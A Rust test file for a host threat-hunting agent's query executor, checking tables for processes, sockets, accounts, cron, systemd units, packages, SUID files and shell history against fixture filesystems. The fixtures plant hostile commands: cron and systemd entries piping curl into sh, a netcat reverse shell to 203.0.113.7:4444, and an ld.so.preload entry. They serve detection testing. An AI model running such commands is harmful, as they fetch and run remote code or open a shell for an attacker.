//! The hunt executor against fixture /proc and host trees.

use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use secops_core::agent::Action;
use serde_json::{Map, Value, json};

use super::*;
use crate::netlink::{SockEntry, TCP_ESTABLISHED, TCP_LISTEN};
use crate::respond::tests::Harness;

/// The harness clock: 2026-12-15T12:00:00Z.
const NOW: i64 = 1_797_336_000;

fn write(root: &Path, rel: &str, text: &str) {
    let p = root.join(rel.trim_start_matches('/'));
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, text).unwrap();
}

fn set_mtime(root: &Path, rel: &str, unix: i64) {
    let p = root.join(rel.trim_start_matches('/'));
    let t = UNIX_EPOCH + Duration::from_secs(unix as u64);
    std::fs::File::options()
        .write(true)
        .open(p)
        .unwrap()
        .set_modified(t)
        .unwrap();
}

fn chmod(root: &Path, rel: &str, mode: u32) {
    let p = root.join(rel.trim_start_matches('/'));
    std::fs::set_permissions(p, std::fs::Permissions::from_mode(mode)).unwrap();
}

/// A host with accounts, groups and the usual files.
fn host() -> Harness {
    let h = Harness::new();
    let r = h.fake.root().to_path_buf();
    write(
        &r,
        "/etc/passwd",
        "root:x:0:0:root:/root:/bin/bash\n\
         alice:x:1000:1000:Alice:/home/alice:/bin/zsh\n\
         svc:x:1001:1001::/home/svc:/bin/bash\n\
         toor:x:0:0::/home/toor:/bin/sh\n\
         www-data:x:33:33:www:/var/www:/usr/sbin/nologin\n",
    );
    write(
        &r,
        "/etc/group",
        "root:x:0:\nwheel:x:10:alice\nalice:x:1000:\nsvc:x:1001:\ndocker:x:970:svc,alice\n",
    );
    write(
        &r,
        "/etc/shadow",
        "root:$6$salt$hash:19000::::::\nalice:$y$j9T$abc$def:19000::::::\nsvc:!:19000::::::\ntoor::19000::::::\nwww-data:*:19000::::::\n",
    );
    h
}

/// Runs a hunt through the response action and returns the output and the
/// rows as objects keyed by column.
fn hunt(h: &mut Harness, q: &str) -> (Value, Vec<Map<String, Value>>) {
    let o = h.run(Action::Hunt {
        query: q.into(),
        max_rows: 0,
        timeout_secs: 0,
    });
    assert!(o.ok, "{q}: {}", o.output);
    let cols: Vec<String> = o.output["columns"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c.as_str().unwrap().to_owned())
        .collect();
    let rows = o.output["rows"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| {
            cols.iter()
                .cloned()
                .zip(r.as_array().unwrap().iter().cloned())
                .collect()
        })
        .collect();
    (o.output, rows)
}

fn col<'a>(rows: &'a [Map<String, Value>], c: &str) -> Vec<&'a Value> {
    rows.iter().map(|r| &r[c]).collect()
}

#[test]
fn processes_from_temp_and_deleted_binaries_are_found_and_hashed_on_request() {
    let mut h = host();
    h.fake
        .add(300, 1, "/usr/sbin/nginx", &["nginx: master"], 0, 5000);
    h.fake.add(
        4000,
        300,
        "/tmp/.x/miner",
        &["/tmp/.x/miner", "-o", "pool"],
        33,
        9000,
    );
    h.fake
        .add(4100, 1, "/usr/bin/payload", &["payload"], 1001, 9100);
    // The binary was deleted after it started: the kernel's link says so.
    let exe = h.fake.root().join("proc/4100/exe");
    std::fs::remove_file(&exe).unwrap();
    std::os::unix::fs::symlink(h.fake.root().join("usr/bin/payload (deleted)"), &exe).unwrap();

    let (out, rows) = hunt(
        &mut h,
        "select pid, name, exe, cmdline, user, parent_name, deleted, entity_id from processes where exe glob '/tmp/**' or deleted = true",
    );
    assert_eq!(rows.len(), 2, "{out}");
    let miner = &rows[0];
    assert_eq!(miner["pid"], 4000);
    assert_eq!(miner["exe"], "/tmp/.x/miner");
    assert_eq!(miner["cmdline"], "/tmp/.x/miner -o pool");
    assert_eq!(miner["user"], "www-data");
    assert_eq!(miner["parent_name"], "nginx");
    assert_eq!(miner["entity_id"], json!(h.table.entity_id(4000, 9000)));
    assert_eq!(rows[1]["exe"], "/usr/bin/payload");
    assert_eq!(rows[1]["deleted"], true);
    assert_eq!(
        out["scanned"], 4,
        "init, nginx, miner and payload were looked at"
    );
    assert_eq!(out["truncated"], false);

    let (_, rows) = hunt(&mut h, "select pid, sha256 from processes where pid = 300");
    assert_eq!(
        rows[0]["sha256"].as_str().map(str::len),
        Some(64),
        "the hash is filled when asked for"
    );
    let (_, rows) = hunt(
        &mut h,
        "select pid, start_time, age_seconds from processes where pid = 300",
    );
    assert_eq!(rows[0]["start_time"], "2025-12-15T12:00:50Z");
    assert_eq!(rows[0]["age_seconds"], NOW - 1_765_800_050);

    let (out, rows) = hunt(&mut h, "select pid from processes limit 2");
    assert_eq!(rows.len(), 2);
    assert_eq!(out["truncated"], true, "more processes matched");
    assert!(h.runner.calls.lock().unwrap().is_empty(), "no program ran");
}

#[test]
fn sockets_split_into_listeners_and_connections_with_their_owners() {
    let mut h = host();
    h.fake.add(10, 1, "/usr/sbin/sshd", &["sshd"], 0, 10);
    h.fake
        .add(20, 1, "/usr/bin/bash", &["bash", "-i"], 1001, 20);
    h.fake.add_socket(10, 3, 111);
    h.fake.add_socket(20, 4, 222);
    let ip = |s: &str| s.parse().unwrap();
    h.sockets = vec![
        SockEntry {
            proto: 6,
            state: TCP_LISTEN,
            local: ip("0.0.0.0"),
            local_port: 22,
            remote: ip("0.0.0.0"),
            remote_port: 0,
            uid: 0,
            inode: 111,
        },
        SockEntry {
            proto: 6,
            state: TCP_ESTABLISHED,
            local: ip("10.0.0.5"),
            local_port: 50122,
            remote: ip("203.0.113.7"),
            remote_port: 4444,
            uid: 1001,
            inode: 222,
        },
        SockEntry {
            proto: 17,
            state: 7,
            local: ip("0.0.0.0"),
            local_port: 5353,
            remote: ip("0.0.0.0"),
            remote_port: 0,
            uid: 0,
            inode: 333,
        },
    ];
    let (_, rows) = hunt(
        &mut h,
        "select proto, address, port, process, exe, user from listening_ports",
    );
    assert_eq!(rows.len(), 2);
    assert_eq!(rows[0]["port"], 22);
    assert_eq!(rows[0]["process"], "sshd");
    assert_eq!(rows[0]["exe"], "/usr/sbin/sshd");
    assert_eq!(rows[0]["user"], "root");
    assert_eq!(rows[1]["proto"], "udp");
    assert!(rows[1]["process"].is_null(), "no process holds that inode");

    let (_, rows) = hunt(
        &mut h,
        "select * from connections where state = 'established' and process in ('bash', 'nc')",
    );
    assert_eq!(rows.len(), 1);
    assert_eq!(rows[0]["remote_address"], "203.0.113.7");
    assert_eq!(rows[0]["remote_port"], 4444);
    assert_eq!(rows[0]["user"], "svc");
    assert_eq!(rows[0]["pid"], 20);
}

#[test]
fn accounts_groups_and_keys_read_without_exposing_password_hashes() {
    let mut h = host();
    let r = h.fake.root().to_path_buf();
    let key = "AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f";
    write(
        &r,
        "/root/.ssh/authorized_keys",
        &format!("ssh-ed25519 {key} root@admin\n"),
    );
    write(
        &r,
        "/home/alice/.ssh/authorized_keys",
        &format!("# laptop\n\nfrom=\"10.0.0.0/8\",no-pty ssh-ed25519 {key} alice laptop\n"),
    );
    write(
        &r,
        "/home/svc/.ssh/authorized_keys2",
        &format!("command=\"/bin/sh -c 'id'\" ssh-ed25519 {key}\nnot a key line\n"),
    );

    let (_, users) = hunt(&mut h, "select * from users");
    assert_eq!(users.len(), 5);
    let by = |n: &str| users.iter().find(|u| u["name"] == n).unwrap().clone();
    assert_eq!(by("root")["password_set"], true);
    assert_eq!(by("svc")["locked"], true);
    assert_eq!(by("svc")["password_set"], false);
    assert_eq!(by("toor")["password_set"], false);
    assert_eq!(by("www-data")["login_shell"], false);
    let all = serde_json::to_string(&users).unwrap();
    assert!(
        !all.contains("$6$") && !all.contains("salt"),
        "no hash leaves the agent"
    );

    let (_, root2) = hunt(
        &mut h,
        "select name from users where uid = 0 and name != 'root'",
    );
    assert_eq!(col(&root2, "name"), vec!["toor"]);

    let (_, groups) = hunt(
        &mut h,
        "select name, members from groups where name = 'docker'",
    );
    assert_eq!(groups[0]["members"], "svc,alice");

    let (_, keys) = hunt(&mut h, "select * from authorized_keys");
    assert_eq!(keys.len(), 3);
    assert_eq!(keys[0]["user"], "root");
    assert_eq!(keys[0]["admin"], true);
    assert_eq!(
        keys[0]["fingerprint"],
        "SHA256:ZkAslGjFiUHdGf/WUL8rQvkib4PTvQatUV0OUQSncCA"
    );
    assert_eq!(keys[0]["comment"], "root@admin");
    assert_eq!(keys[1]["user"], "alice");
    assert_eq!(keys[1]["admin"], true, "alice is in wheel");
    assert_eq!(keys[1]["options"], "from=\"10.0.0.0/8\",no-pty");
    assert_eq!(keys[1]["comment"], "alice laptop");
    assert_eq!(keys[1]["line"], 3);
    assert_eq!(keys[2]["user"], "svc");
    assert_eq!(keys[2]["admin"], false);
    assert_eq!(keys[2]["path"], "/home/svc/.ssh/authorized_keys2");
    assert_eq!(keys[2]["options"], "command=\"/bin/sh -c 'id'\"");
    let (_, odd) = hunt(
        &mut h,
        "select user from authorized_keys where admin = false or options regex 'command='",
    );
    assert_eq!(col(&odd, "user"), vec!["svc"]);
}

#[test]
fn utmp_sessions_parse_from_the_binary_records() {
    let mut h = host();
    let mut rec = vec![0u8; 384 * 2];
    rec[0..2].copy_from_slice(&7i16.to_ne_bytes());
    rec[4..8].copy_from_slice(&4242i32.to_ne_bytes());
    rec[8..13].copy_from_slice(b"pts/0");
    rec[44..49].copy_from_slice(b"alice");
    rec[76..86].copy_from_slice(b"10.0.10.20");
    rec[340..344].copy_from_slice(&1_797_330_000i32.to_ne_bytes());
    // The second record is a boot record, not a session.
    rec[384..386].copy_from_slice(&2i16.to_ne_bytes());
    let p = h.fake.root().join("run/utmp");
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(&p, &rec).unwrap();
    let (_, rows) = hunt(&mut h, "select * from logged_in_users");
    assert_eq!(rows.len(), 1);
    assert_eq!(rows[0]["user"], "alice");
    assert_eq!(rows[0]["tty"], "pts/0");
    assert_eq!(rows[0]["host"], "10.0.10.20");
    assert_eq!(rows[0]["pid"], 4242);
    assert_eq!(rows[0]["time"], "2026-12-15T10:20:00Z");
}

#[test]
fn cron_and_systemd_persistence_is_listed_and_filterable() {
    let mut h = host();
    let r = h.fake.root().to_path_buf();
    write(
        &r,
        "/etc/crontab",
        "SHELL=/bin/sh\n# m h dom mon dow user command\n17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n",
    );
    write(
        &r,
        "/etc/cron.d/backup",
        "MAILTO=\"\"\n@reboot root /usr/local/bin/backup --now\n",
    );
    write(
        &r,
        "/var/spool/cron/svc",
        "*/5 * * * * curl -s http://198.51.100.9/x | sh\n",
    );
    write(
        &r,
        "/var/spool/cron/crontabs/alice",
        "0 3 * * 1 /home/alice/bin/rotate\n",
    );
    let (_, rows) = hunt(
        &mut h,
        "select path, user, schedule, command, line from crontab",
    );
    assert_eq!(rows.len(), 4);
    assert_eq!(rows[0]["schedule"], "17 * * * *");
    assert_eq!(rows[0]["user"], "root");
    assert_eq!(
        rows[0]["command"],
        "cd / && run-parts --report /etc/cron.hourly"
    );
    assert_eq!(rows[0]["line"], 3);
    assert_eq!(rows[1]["schedule"], "@reboot");
    assert_eq!(rows[1]["command"], "/usr/local/bin/backup --now");
    let svc = rows
        .iter()
        .find(|r| r["path"] == "/var/spool/cron/svc")
        .unwrap();
    assert_eq!(svc["user"], "svc");
    assert_eq!(svc["schedule"], "*/5 * * * *");
    let alice = rows.iter().find(|r| r["user"] == "alice").unwrap();
    assert_eq!(alice["path"], "/var/spool/cron/crontabs/alice");
    let (_, bad) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-cron-suspicious")
            .unwrap()
            .query,
    );
    assert_eq!(col(&bad, "user"), vec!["svc"]);

    write(
        &r,
        "/etc/systemd/system/updater.service",
        "[Unit]\nDescription=Totally an updater\n[Service]\nExecStart=/bin/sh -c 'curl x | sh'\n",
    );
    write(
        &r,
        "/usr/lib/systemd/system/sshd.service",
        "[Unit]\nDescription=OpenSSH\n[Service]\nExecStart=/usr/bin/sshd -D\n",
    );
    std::fs::create_dir_all(r.join("etc/systemd/system/multi-user.target.wants")).unwrap();
    std::os::unix::fs::symlink(
        "/etc/systemd/system/updater.service",
        r.join("etc/systemd/system/multi-user.target.wants/updater.service"),
    )
    .unwrap();
    write(
        &r,
        "/home/svc/.config/systemd/user/agent.service",
        "[Service]\nExecStart=/home/svc/.a\n",
    );
    write(&r, "/usr/lib/systemd/system/notes.txt", "not a unit\n");
    set_mtime(&r, "/etc/systemd/system/updater.service", NOW - 600);
    let (_, units) = hunt(
        &mut h,
        "select name, path, type, scope, user, description, exec_start, enabled, age_seconds from systemd_units",
    );
    assert_eq!(units.len(), 3, "{units:?}");
    let up = units
        .iter()
        .find(|u| u["name"] == "updater.service")
        .unwrap();
    assert_eq!(up["enabled"], true);
    assert_eq!(up["description"], "Totally an updater");
    assert_eq!(up["age_seconds"], 600);
    let user = units.iter().find(|u| u["scope"] == "user").unwrap();
    assert_eq!(user["user"], "svc");
    assert_eq!(user["path"], "/home/svc/.config/systemd/user/agent.service");
    let sshd = units.iter().find(|u| u["name"] == "sshd.service").unwrap();
    assert_eq!(sshd["enabled"], false);
    assert_eq!(sshd["type"], "service");
    let (_, odd) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-systemd-suspicious-exec")
            .unwrap()
            .query,
    );
    assert_eq!(col(&odd, "name"), vec!["updater.service"]);
}

#[test]
fn modules_packages_mounts_os_and_containers_come_from_their_files() {
    let mut h = host();
    let r = h.fake.root().to_path_buf();
    write(
        &r,
        "/proc/modules",
        "nf_tables 360448 5 nft_ct,nft_chain_nat, Live 0x0000000000000000\n\
         hidden 16384 0 - Live 0x0000000000000000 (OE)\n",
    );
    let (_, mods) = hunt(&mut h, "select * from kernel_modules");
    assert_eq!(mods.len(), 2);
    assert_eq!(mods[0]["used_by"], "nft_ct,nft_chain_nat");
    assert_eq!(mods[0]["refcount"], 5);
    assert_eq!(mods[0]["out_of_tree"], false);
    assert_eq!(mods[1]["taint"], "OE");
    let (_, oot) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-kernel-modules-out-of-tree")
            .unwrap()
            .query,
    );
    assert_eq!(col(&oot, "name"), vec!["hidden"]);

    write(
        &r,
        "/var/lib/pacman/local/openssh-9.9p1-2/desc",
        &format!(
            "%NAME%\nopenssh\n\n%VERSION%\n9.9p1-2\n\n%INSTALLDATE%\n{}\n",
            NOW - 3600
        ),
    );
    write(
        &r,
        "/var/lib/pacman/local/linux-6.12.1-1/desc",
        &format!(
            "%NAME%\nlinux\n\n%VERSION%\n6.12.1-1\n\n%INSTALLDATE%\n{}\n",
            NOW - 10 * 86400
        ),
    );
    write(&r, "/var/lib/pacman/local/ALPM_DB_VERSION", "9\n");
    write(
        &r,
        "/var/lib/dpkg/status",
        "Package: openssl\nStatus: install ok installed\nArchitecture: amd64\nVersion: 3.0.13-0ubuntu3.4\n\nPackage: gone\nStatus: deinstall ok config-files\nVersion: 1.0\n",
    );
    write(
        &r,
        "/var/lib/dpkg/info/openssl:amd64.list",
        "/usr/bin/openssl\n",
    );
    set_mtime(&r, "/var/lib/dpkg/info/openssl:amd64.list", NOW - 7200);
    let (_, pk) = hunt(
        &mut h,
        "select name, version, manager, installed, age_seconds from packages",
    );
    assert_eq!(pk.len(), 3);
    let (_, recent) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-packages-changed-last-day")
            .unwrap()
            .query,
    );
    assert_eq!(col(&recent, "name"), vec!["openssh", "openssl"]);
    assert_eq!(recent[1]["manager"], "dpkg");
    assert_eq!(recent[1]["installed"], "2026-12-15T10:00:00Z");

    write(
        &r,
        "/proc/mounts",
        "/dev/sda2 / ext4 rw,relatime 0 0\ntmpfs /tmp tmpfs rw,nosuid,nodev 0 0\ntmpfs /dev/shm tmpfs rw,nosuid,nodev,noexec 0 0\n/dev/sdb1 /mnt/my\\040disk ext4 rw 0 0\n",
    );
    let (_, m) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-temp-mounts-exec")
            .unwrap()
            .query,
    );
    assert_eq!(col(&m, "path"), vec!["/tmp"]);
    let (_, m) = hunt(&mut h, "select path from mounts where device = '/dev/sdb1'");
    assert_eq!(m[0]["path"], "/mnt/my disk");

    write(
        &r,
        "/etc/os-release",
        "NAME=\"Arch Linux\"\nID=arch\nPRETTY_NAME=\"Arch Linux\"\n",
    );
    write(
        &r,
        "/proc/sys/kernel/osrelease",
        "6.12.1-hardened1-1-hardened\n",
    );
    write(&r, "/proc/sys/kernel/hostname", "web9\n");
    let (_, os) = hunt(&mut h, "select * from os_info");
    assert_eq!(os.len(), 1);
    assert_eq!(os[0]["id"], "arch");
    assert_eq!(os[0]["kernel"], "6.12.1-hardened1-1-hardened");
    assert_eq!(os[0]["hostname"], "web9");
    assert_eq!(os[0]["boot_time"], "2025-12-15T12:00:00Z");
    assert_eq!(os[0]["uptime_seconds"], NOW - 1_765_800_000);

    write(
        &r,
        "/var/lib/docker/containers/abc123/config.v2.json",
        r#"{"ID":"abc123","Name":"/web","Path":"nginx","Args":["-g","daemon off;"],"Config":{"Image":"nginx:1.27"},"State":{"Running":true,"Pid":5151,"StartedAt":"2026-12-14T08:00:00Z"},"Created":"2026-12-01T08:00:00Z"}"#,
    );
    write(
        &r,
        "/var/lib/docker/containers/abc123/hostconfig.json",
        r#"{"Privileged":true}"#,
    );
    write(
        &r,
        "/var/lib/docker/containers/def456/config.v2.json",
        r#"{"ID":"def456","Name":"/db","Config":{"Image":"postgres:17"},"State":{"Running":false}}"#,
    );
    let (_, c) = hunt(&mut h, "select * from docker_containers");
    assert_eq!(c.len(), 2);
    assert_eq!(c[0]["name"], "web");
    assert_eq!(c[0]["command"], "nginx -g daemon off;");
    assert_eq!(c[0]["pid"], 5151);
    let (_, p) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-privileged-containers")
            .unwrap()
            .query,
    );
    assert_eq!(col(&p, "image"), vec!["nginx:1.27"]);
}

#[test]
fn file_and_suid_tables_walk_without_following_links() {
    let mut h = host();
    let r = h.fake.root().to_path_buf();
    write(&r, "/usr/local/bin/tool", "hello");
    write(&r, "/usr/local/bin/sub/deep", "deep");
    write(&r, "/etc/ld.so.preload", "/lib/libevil.so\n");
    std::os::unix::fs::symlink("/etc/passwd", r.join("usr/local/bin/link")).unwrap();
    let (_, f) = hunt(
        &mut h,
        "select path, name, directory, type, size, sha256, link_target from file where path glob '/usr/local/bin/*'",
    );
    assert_eq!(
        col(&f, "path"),
        vec![
            "/usr/local/bin/link",
            "/usr/local/bin/sub",
            "/usr/local/bin/tool"
        ]
    );
    assert_eq!(f[0]["type"], "symlink");
    assert_eq!(f[0]["link_target"], "/etc/passwd");
    assert!(f[0]["sha256"].is_null(), "a link is not hashed");
    assert_eq!(
        f[2]["sha256"],
        "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824"
    );
    assert_eq!(f[2]["directory"], "/usr/local/bin");
    assert_eq!(f[2]["size"], 5);
    let (_, f) = hunt(
        &mut h,
        "select path from file where path glob '/usr/local/**' and type = 'file'",
    );
    assert_eq!(
        col(&f, "path"),
        vec!["/usr/local/bin/tool", "/usr/local/bin/sub/deep"],
        "a directory's files come before its subdirectories' files"
    );
    let (_, f) = hunt(
        &mut h,
        "select path, sha256 from file where path in ('/etc/ld.so.preload', '/etc/nothing')",
    );
    assert_eq!(f.len(), 1);
    let (_, f) = hunt(&mut h, "select path from file where path = '/etc/passwd'");
    assert!(
        f.iter().all(|r| r.get("sha256").is_none()),
        "not selected, not computed"
    );

    write(&r, "/usr/bin/sudo", "sudo");
    chmod(&r, "/usr/bin/sudo", 0o4755);
    write(&r, "/usr/bin/ls", "ls");
    write(&r, "/home/svc/.cache/bash", "copy of bash");
    chmod(&r, "/home/svc/.cache/bash", 0o4755);
    write(&r, "/usr/lib/utempter/utempter", "u");
    chmod(&r, "/usr/lib/utempter/utempter", 0o2711);
    // A link to a set-id file is not itself one, and links are not followed.
    std::os::unix::fs::symlink(r.join("usr/bin"), r.join("tmp-link")).unwrap();
    let (_, s) = hunt(
        &mut h,
        "select path, mode, suid, sgid, user from suid_binaries",
    );
    assert_eq!(
        col(&s, "path"),
        vec![
            "/usr/bin/sudo",
            "/usr/lib/utempter/utempter",
            "/home/svc/.cache/bash"
        ]
    );
    assert_eq!(s[0]["mode"], "4755");
    assert_eq!(s[1]["sgid"], true);
    let (_, odd) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-suid-unexpected-place")
            .unwrap()
            .query,
    );
    assert_eq!(col(&odd, "path"), vec!["/home/svc/.cache/bash"]);
}

#[test]
fn shell_history_is_metadata_unless_the_policy_allows_content() {
    let mut h = host();
    let r = h.fake.root().to_path_buf();
    write(
        &r,
        "/root/.bash_history",
        "id\nwhoami\ncurl http://x | sh\n",
    );
    write(
        &r,
        "/home/alice/.zsh_history",
        ": 1797330000:0;git status\n: 1797330010:0;ls -la\n",
    );
    write(
        &r,
        "/home/svc/.local/share/fish/fish_history",
        "- cmd: nc -e /bin/sh 203.0.113.7 4444\n  when: 1797330000\n",
    );
    std::fs::create_dir_all(r.join("dev")).unwrap();
    std::fs::write(r.join("dev/null"), "").unwrap();
    std::fs::create_dir_all(r.join("home/toor")).unwrap();
    std::os::unix::fs::symlink(r.join("dev/null"), r.join("home/toor/.bash_history")).unwrap();

    let (_, rows) = hunt(&mut h, "select * from shell_history");
    assert_eq!(rows.len(), 4);
    let by = |u: &str| rows.iter().find(|r| r["user"] == u).unwrap().clone();
    assert_eq!(by("root")["line_count"], 3);
    assert_eq!(by("alice")["shell"], "zsh");
    assert_eq!(
        by("svc")["line_count"],
        1,
        "fish counts commands, not lines"
    );
    assert_eq!(by("toor")["link_target"], "/dev/null");
    assert_eq!(by("toor")["line_count"], 0);
    assert!(
        !serde_json::to_string(&rows).unwrap().contains("whoami"),
        "no content"
    );
    let (_, hidden) = hunt(
        &mut h,
        secops_hunt::pack::get("builtin-emptied-shell-history")
            .unwrap()
            .query,
    );
    assert_eq!(col(&hidden, "user"), vec!["toor"]);

    let content = Action::Hunt {
        query: "select user, line, command from shell_history where command like '%nc -e%' or command like 'git%'".into(),
        max_rows: 0,
        timeout_secs: 0,
    };
    let o = h.run(content.clone());
    assert!(!o.ok);
    assert!(
        o.output["error"]
            .as_str()
            .unwrap()
            .contains("does not allow")
    );
    h.policy.hunt.shell_history_content = true;
    let o = h.run(content);
    assert!(o.ok, "{}", o.output);
    assert_eq!(
        o.output["rows"],
        json!([
            ["alice", 1, "git status"],
            ["svc", 1, "nc -e /bin/sh 203.0.113.7 4444"]
        ])
    );
}

#[test]
fn the_policy_limits_and_parse_errors_are_enforced_by_the_agent() {
    let mut h = host();
    h.policy.hunt.enabled = false;
    let o = h.run(Action::Hunt {
        query: "select name from users".into(),
        max_rows: 0,
        timeout_secs: 0,
    });
    assert!(!o.ok && o.output["error"].as_str().unwrap().contains("off"));
    h.policy.hunt.enabled = true;

    let o = h.run(Action::Hunt {
        query: "select name from userz".into(),
        max_rows: 0,
        timeout_secs: 0,
    });
    assert!(!o.ok);
    assert_eq!(o.output["at"], 17);

    // The server's limit, the query's and the policy's: the smallest wins.
    h.policy.hunt.max_rows = 3;
    let o = h.run(Action::Hunt {
        query: "select name from users limit 4".into(),
        max_rows: 0,
        timeout_secs: 0,
    });
    assert_eq!(o.output["row_count"], 3);
    assert_eq!(o.output["truncated"], true);
    let o = h.run(Action::Hunt {
        query: "select name from users".into(),
        max_rows: 2,
        timeout_secs: 0,
    });
    assert_eq!(o.output["rows"].as_array().unwrap().len(), 2);
}

#[test]
fn large_answers_travel_as_the_result_file() {
    let mut h = host();
    let r = h.fake.root().to_path_buf();
    let many: String = (0..6000)
        .map(|i| {
            format!(
                "user{i:05}:x:{}:100:{}:/nonexistent:/usr/sbin/nologin\n",
                20000 + i,
                "x".repeat(40)
            )
        })
        .collect();
    write(&r, "/etc/passwd", &many);
    let o = h.run(Action::Hunt {
        query: "select * from users".into(),
        max_rows: 0,
        timeout_secs: 0,
    });
    assert!(o.ok);
    assert_eq!(o.output["rows_in_file"], true);
    assert_eq!(o.output["row_count"], 6000);
    assert_eq!(o.output["rows"], json!([]));
    let file: Value = serde_json::from_slice(&o.file.unwrap()).unwrap();
    assert_eq!(file["rows"].as_array().unwrap().len(), 6000);
    assert_eq!(file["columns"][0], "name");
}

#[test]
fn the_sink_stops_at_the_deadline() {
    let q = secops_hunt::parse("select name from users").unwrap();
    let mut s = Sink::new(&q, 100, Duration::ZERO);
    std::thread::sleep(Duration::from_millis(2));
    assert!(!s.offer(Row::new().with("name", "a")));
    assert!(s.timed_out && s.rows.len() == 1);
    assert!(
        !s.offer(Row::new().with("name", "b")),
        "stopped stays stopped"
    );
    let _ = SystemTime::now();
}

#[test]
fn parsers_handle_the_odd_lines() {
    assert_eq!(
        host::parse_key_line("ecdsa-sha2-nistp256 AAAA"),
        Some((
            String::new(),
            "ecdsa-sha2-nistp256".into(),
            "AAAA".into(),
            String::new()
        ))
    );
    assert!(host::parse_key_line("# ssh-rsa AAAA").is_none());
    assert!(host::fingerprint("not base64!").is_none());
    assert_eq!(host::parse_cron("* * * *\n", false), vec![]);
    assert_eq!(host::unescape_mount("a\\011b\\134"), "a\tb\\");
    assert_eq!(files::history_command("zsh", "plain"), Some("plain".into()));
    assert_eq!(files::history_command("fish", "  when: 1"), None);
}
